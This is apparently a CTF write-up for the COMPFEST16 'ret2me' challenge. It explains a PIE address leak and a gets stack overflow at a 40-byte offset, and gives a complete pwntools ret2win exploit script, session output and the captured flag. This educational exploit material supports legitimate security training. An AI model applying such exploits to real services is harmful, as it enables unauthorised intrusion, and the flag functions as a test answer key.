Category: Binary Exploitation

Description:
>your classic ret2me challenge. ee, ME?? umm okay, good luck.

### Write-up
This challenge involves bypassing modern security protections (PIE) using an information leak to achieve a classic "ret2win" exploit via a stack buffer overflow.

#### **1. Initial Reconnaissance**

First, we run `checksec` on the provided binary to understand its security mitigations.

```bash
$ checksec ./chall
[*] '/home/alex/python/chall'
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
```
This output gives us three critical clues:
*   **`Stack: No canary found`**: This is the most important finding. It means there is no stack canary, making a simple stack buffer overflow possible. We can overwrite the return address without the program crashing prematurely.
*   **`NX: NX enabled`**: The stack is "Non-Executable," so we cannot inject and run our own shellcode. We must reuse existing code from the binary.
*   **`PIE: PIE enabled`**: The binary's code is loaded at a random address each time it runs. This means we cannot hardcode the address of a function we want to call. We will need an information leak to bypass this.

#### **2. Identifying the Vulnerabilities**

The challenge has two key vulnerabilities that we exploit in combination:

1.  **Information Leak**: Upon connecting to the service, it prints a welcome message followed by a memory address (e.g., `try to hack me, if you can~ 0x...`). This address is a leak that bypasses PIE by revealing the location of a useful function in memory for that specific execution. Static analysis shows this is the address of a `win` function that spawns a shell.
2.  **Stack Buffer Overflow**: The program reads user input into a buffer on the stack using an unsafe function (`gets`), which does not check the input length. This allows us to provide more data than the buffer can hold, overflowing it and overwriting the saved return address on the stack.

#### **3. Crafting the Exploit**

The goal is to overwrite the return address with the leaked address of the `win` function. When the current function returns, it will jump to our `win` function instead of its intended destination, giving us a shell.

The exploit script automates this process:

1.  **Connect** to the remote service.
2.  **Receive** data until the `0x` prefix of the leaked address.
3.  **Parse** the leaked address and convert it to an integer.
4.  **Construct the payload.** The key is knowing the offset (distance in bytes) from the start of our input buffer to the return address on the stack. For this binary, the offset is **40 bytes**. We create a payload consisting of 40 bytes of padding, immediately followed by the 8-byte leaked address.
5.  **Send** the payload and switch to interactive mode to use the shell.

Additional note:
```bash
$ pwn cyclic 40
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaa

$ nc aka.alexhere.me 3339
pwn sanity check ehe
ups, i leak my secret : 0x62bbc8601272
try to hack me, if you can~
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaa
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaa
u yap alot, that wont do :/
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaa

# Here why we know the offset is 40
```


```python
from pwn import *

# configure target and context
host = args.HOST or "aka.alexhere.me"
port = int(args.PORT or 3339)
exe = context.binary = ELF(args.EXE or "./chall", checksec=False)

# GDB script
gdbscript = """
b main
c
"""

# start function to handle local or remote execution
def start(argv=[], *a, **kw):
    if args.LOCAL:
        argv = argv or [exe.path]
        if args.GDB:
            return gdb.debug(argv, gdbscript=gdbscript, *a, **kw)
        return process(argv, *a, **kw)
    return remote(host, port, *a, **kw)

# function to safely flatten input while avoiding certain characters
def safe_flat(*args, unsafe_chars=b"\n", **kwargs):
    p = flat(args, **kwargs)
    if any(c in unsafe_chars for c in p):
        raise ValueError("unsafe:", p)
    return p

# start the exploit
io = start()

# receive the address of the win function
io.recvuntil(b"0x")
win = int(io.recvline().strip(), 16)

# send payload
payload = flat({0: 0, 40: win})
io.sendline(payload)

# enter interactive mode
io.interactive()
```

#### **4. Capturing the Flag**

Running the exploit script successfully overwrites the return address, hijacks the program's control flow, and executes the `win` function. This gives us a shell on the remote server, from which we can read the flag.

```bash
(.venv) alex@dragonite:~/python$ python3 solve.py
[+] Opening connection to aka.alexhere.me on port 3339: Done
[*] Switching to interactive mode
try to hack me, if you can~
^@^@^@^@^@^@^@^@caaadaaaeaaafaaagaaahaaaiaaajaaar^B\xfa\x93\xddd^@^@
see ya
ret2win or ret2me mwehehe
COMPFEST16{th1s_1s_th3_ST4rT_0f_y0UR_pwn1ng_J0URn3y_g00d_lUCk_n_hv3_funn_8e02c8c921}

```

**Flag:**
```
COMPFEST16{th1s_1s_th3_ST4rT_0f_y0UR_pwn1ng_J0URn3y_g00d_lUCk_n_hv3_funn_8e02c8c921}
```